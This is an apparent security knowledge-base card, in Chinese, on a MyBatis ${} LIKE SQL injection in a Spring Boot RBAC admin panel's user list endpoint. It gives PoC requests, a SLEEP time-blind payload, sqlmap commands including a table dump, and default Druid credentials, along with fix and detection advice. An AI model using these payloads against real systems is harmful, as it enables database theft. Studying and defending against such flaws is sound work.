---
id: web-generic-sqli-spring-rbac-mybatis-dollar-username-nickname-like
title: Spring Boot RBAC 后台 UserMapper ${} LIKE 注入：getFuzzyUserByPage 的 nickName/userName 拼接，单引号报错、BoundSql 确认拼接与 sqlmap 时间盲注拖库（user:list 权限）
type: scenario
domain: web
path: web/generic/sqli
technique: rbac-user-mapper-nickname-username-like-injection
tags:
- java
- mybatis
- sqli
- like-injection
- spring-boot
- spring-security
- rbac
- time-blind
- error-based
- sqlmap
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1550
  verified_at: '2026-12-25T20:56:19+08:00'
  notes: 已对照原文与截图核对：UserMapper getFuzzyUserByPage 的 ${nickName}/${userName}、Controller→Service→Dao→Mapper 链、@PreAuthorize user:list、单引号 SQLSyntaxErrorException 与 sqlmap userName 时间盲注 8 库均一致。修正：接口路径按抓包改为 GET /api/user（截图请求为 /api/user?page=1&limit=10&userName=&nickName=12，方法上 @GetMapping 无路径），Dict 变体入口改为 /api/dict；12 单引号 -- - 在 MySQL 下引号开启字符串、-- 不生效仍报语法错，原文只贴 BoundSql 未展示成功响应，已把「注释闭合恢复查询」改为 BoundSql 确认拼接并注明边界。dedup：与既有同项目卡为 related（不同端点/参数/权限），dedup_review 成立。
url: /docs/web/generic/sqli/web-generic-sqli-spring-rbac-mybatis-dollar-username-nickname-like/
draft: false
kb_aliases:
- MyBatis ${nickName} 注入
- MyBatis ${userName} 注入
- UserMapper getFuzzyUserByPage 注入
- /api/user 注入
- nickName 单引号报错
- RBAC 用户列表 SQL 注入
- MyBatis 分层审计 SQL 注入
- BoundSql ${} 注入
---

## 一句话结论

Spring Boot + Spring Security + MyBatis 的 RBAC 后台（原文示例项目 my-springsecurity-plus，端口 8088）在 `UserMapper.xml` 的 `getFuzzyUserByPage` 用 `AND u.nick_name like CONCAT('%', ${nickName}, '%')` 与 `AND u.user_name like CONCAT('%', ${userName}, '%')` 拼接用户输入：`nickName=12'` 直接触发 SQL 语法错（`SQLSyntaxErrorException`/「执行了全局异常」），`nickName=12' -- -` 经 BoundSql 断点可见原样拼入（该 payload 在 MySQL 下引号开启字符串、`-- ` 不生效仍报语法错，原文未展示成功响应），sqlmap 用 `userName=1 AND (SELECT 9516 FROM (SELECT(SLEEP(5)))iVfD)` 时间盲注枚举出 8 个数据库；入口 `GET /api/user` 需 `user:list` 权限，登录后即可打。

## 原理

- **sink**：`src/main/resources/mybatis-mappers/UserMapper.xml` 的 `<select id="getFuzzyUserByPage" resultType="...MyUser">` 在 `<where>` 里写：
  ```xml
  <if test="nickName != null and nickName != ''">
    AND u.nick_name like CONCAT('%', ${nickName}, '%')
  </if>
  <if test="userName != null and userName != ''">
    AND u.user_name like CONCAT('%', ${userName}, '%')
  </if>
  ```
  另有 `${params.dataScope}` 数据范围片段。`#{}` 生成 JDBC `?` 参数绑定，`${}` 是 `TextSqlNode` 纯文本替换、直接拼进最终 SQL；在 `BoundSql` 构造处断点可见 `sql` 为 `... WHERE u.nick_name like CONCAT('%', 12' -- - , '%') ORDER BY u.user_id`。
- **调用链（分层追踪）**：`UserController`（`@RequestMapping("/api/user")`，`userList` 方法上为无路径的 `@GetMapping`（即 `GET /api/user`），`@PreAuthorize("hasAnyAuthority('user:list')")`，`@MyLog("查询用户")`）→ `userService.getAllUsersByPage(pageTableRequest.getOffset(), pageTableRequest.getLimit(), myUser)` → `UserServiceImpl`（方法上有 `@DataPermission(deptAlias="d", userAlias="u")`，内部直接 `userDao.getFuzzyUserByPage(myUser)`，未做过滤，PageHelper 分页）→ `UserDao`（`@Mapper` 接口）→ `UserMapper.xml`。`MyUser` 实体由 Spring MVC 请求参数自动绑定（`nickName`/`userName` 均为 String 字段），`PageTableRequest` 提供 `limit`。
- **报错确认与 `-- -` 的边界**：`nickName=12'` 使片段变为 `CONCAT('%', 12', '%')`，单引号不成对，MySQL 抛 `SQLSyntaxErrorException`（「You have an error in your SQL syntax ... near ''」），页面显示「执行了全局异常」，说明输入直接进入 SQL 文本；原文随后用 `nickName=12' -- -`，BoundSql 显示 `CONCAT('%', 12' -- - , '%')`，证明 `${}` 原样拼接。注意该 payload 在 MySQL 下 `'` 开启字符串、`-- ` 位于字符串内不构成注释，查询仍报语法错（原文只贴 BoundSql 未展示成功响应；要真正闭合需用不带引号的表达式，如 `12) -- -`）。可用的注入通道是 `userName` 的数值表达式（见下）。
- **sqlmap 时间盲注**：`userName` 的 `${}` 位于 `CONCAT('%', ..., '%')` 的字符串位置，`userName=1 AND (SELECT 9516 FROM (SELECT(SLEEP(5)))iVfD)`（同请求再带 `nickName=12` 保持 nickName 条件为合法数值）触发 5 秒延迟；sqlmap 判定 `MySQL >= 5.0.12`，列出 8 个数据库（carental、carentalsystem、information_schema、mysql、performance_schema、rbac、student_manager、sys）。
- **鉴权边界**：接口有 `@PreAuthorize("hasAnyAuthority('user:list')")`，请求需带已登录会话（Burp 中 Cookie 含 `remember-me` 与 `JWT`）；注入是登录后 `user:list` 权限（或拿到了该权限的账号）的攻击面，不是未授权前台注入。

## 触发条件

- 目标为 Spring Boot + Spring Security + MyBatis 的 RBAC 后台（原文示例：Spring Boot 2.3.1、Spring Security 5.3.3、mybatis-spring-boot-starter 2.1.2、PageHelper 1.2.13、MySQL），`UserMapper.xml` 中存在 `${}` 拼接进 LIKE 的查询。
- 攻击者已登录并拥有 `user:list` 权限，能访问 `/api/user`。
- 请求参数能绑定到 `MyUser.nickName` / `MyUser.userName`（Spring MVC 实体绑定，无 DTO 白名单）。
- 数据库为 MySQL（时间盲注依赖 `SLEEP`；原文 sqlmap 判定 MySQL >= 5.0.12）。

## 利用步骤

1. 登录后台，从「用户管理」列表页抓包得 `GET /api/user?page=1&limit=10&userName=&nickName=12`；确认返回用户列表 JSON。
2. 代码审计定位：IDEA 全局搜索 mapper XML 中的 `$`，发现 `UserMapper.xml` 的 `${nickName}`/`${userName}`；顺 Mapper id → `UserDao` 接口 → `UserServiceImpl` → `UserController` 找到 `/api/user` 与权限注解（同样方法可追踪 `DictMapper.xml` 的 `${dictName}`）。
3. 报错确认：`nickName=12'` → 页面「执行了全局异常」/ 控制台 `SQLSyntaxErrorException`（`near ''`）。
4. BoundSql 确认：`nickName=12' -- -` 时 BoundSql 显示 `CONCAT('%', 12' -- - , '%')`，确认 `${}` 原样拼接（该 payload 引号开启字符串、`-- ` 不生效，MySQL 仍报语法错，原文未展示成功响应）。
5. sqlmap：`sqlmap -r req.txt -p userName --dbms mysql --batch --dbs`，payload `userName=1 AND (SELECT 9516 FROM (SELECT(SLEEP(5)))iVfD)&nickName=12` 触发 5 秒延迟 → 枚举 8 个库（含 `rbac`）→ 继续 `-D rbac --tables --dump` 拖库。
6. 调试确认（可选）：在 `UserController.userList`、`UserServiceImpl.getAllUsersByPage`、`BoundSql` 构造处断点，看 `myUser.nickName` 与 `sql` 字段中 payload 是否原样拼入。

## PoC

```http
GET /api/user?page=1&limit=10&nickName=12' HTTP/1.1
Host: 127.0.0.1:8088
Cookie: remember-me=<...>; JWT=<...>
# → SQLSyntaxErrorException / "执行了全局异常"

GET /api/user?page=1&limit=10&nickName=12' -- - HTTP/1.1
Host: 127.0.0.1:8088
Cookie: remember-me=<...>; JWT=<...>
# → BoundSql: ... WHERE u.nick_name like CONCAT('%', 12' -- - , '%') ORDER BY u.user_id（该 payload 在 MySQL 下仍报语法错，仅用于确认拼接）
```

```bash
# sqlmap（原文 -r req.txt，注入点为 userName）
sqlmap -r req.txt -p userName --dbms mysql --batch --dbs
# Parameter: userName (GET)  Type: time-based blind
#   Payload: page=1&limit=10&userName=1 AND (SELECT 9516 FROM (SELECT(SLEEP(5)))iVfD)&nickName=12
# available databases [8]:
#   carental, carentalsystem, information_schema, mysql, performance_schema, rbac, student_manager, sys
```

## 变体与关联

- **同项目 Dict（不重复建卡）**：`DictMapper.xml` `getFuzzyDictByPage` 的 `AND di.dict_name like CONCAT('%', ${dictName}, '%')`，入口 `GET /api/dict?page=1&limit=10&dictName=1`（`dict:list`；原文抓包响应为 201/405 + 「执行了全局异常」语义）；该点及 `DeptMapper` `${params.dataScope}` 已由既有卡 [[web-generic-sqli-spring-rbac-mybatis-dollar-dictname-datascope]] 覆盖。
- **同型 MyBatis `${}` LIKE 注入（不同项目）**：[[web-generic-sqli-docsys-getuserlist-mybatis-like]]、[[web-generic-sqli-crmeb-java-mybatis-dollar-concat-injection]]、[[web-generic-sqli-cynthia-user-list-like-time-blind]]、[[web-generic-sqli-newbeemall-mybatis-dollar-goodsname-keyword]]。
- **审计方法 / 边界**：分层请求链路追踪见 [[code-analysis-source-audit-java-web-request-chain-injection-trace]]；`${}` 与 `#{}`、LIKE/ORDER BY 拼接边界见 [[code-analysis-source-audit-java-preparedstatement-misuse-in-like-orderby]]。
- **同文其它审计发现（原文只做配置观察/静态判断，未给利用实测）**：`SpringSecurityConfig` 用 `web.ignoring().antMatchers(...)` 放行 GET `/swagger-resources/**`、`/swagger-ui.html`、`/v2/**`、`/druid/**`、`/actuator/**` 及 POST `/druid/**`（swagger/druid/actuator 匿名可达）；`application.yml` 中 `management.endpoints.web.exposure.include: info, health, beans, env, metrics`；Druid `stat-view-servlet` 账号口令 `admin/admin` 且无验证码/防爆破机制（原文仅提出可爆破，未实测）；fastjson 1.2.56 已引入但全项目未调用 `JSON.parseObject/JSON.toJSONString`；Thymeleaf 3.0.11 仅用 `th:text` 未用 `th:utext` 且无可控模板名 → SSTI/XSS 未成立。
- **边界**：无 `user:list` 权限打不到该接口；若把 `${}` 改为 `#{}` 或对参数做白名单/转义，注入消失。

## 检测与防御

- **修复**：`UserMapper.xml` 中把 LIKE 的 `${nickName}`/`${userName}` 改为 `#{nickName}`/`#{userName}` 并写 `CONCAT('%', #{nickName}, '%')`（或 Criterion/Example 方式）；排序与 `params.dataScope` 等必须拼接处做服务端白名单；给 `MyUser` 接收字段加长度/字符校验。
- **检测**：`/api/user` 的 `nickName`/`userName` 出现 `'`、`--`、`SLEEP(`、`AND (SELECT` 等；响应「执行了全局异常」/`SQLSyntaxErrorException` 日志；sqlmap UA/高频请求；数据库慢查询日志出现 `CONCAT('%'` 后带子查询。
- **加固**：全库搜索 mapper XML 中的 `${` 清单逐一评审；最小权限（`user:list` 不下发普通账号）；WAF 注入规则 + 参数化强制规范；统一异常处理不回显可区分的报错细节。
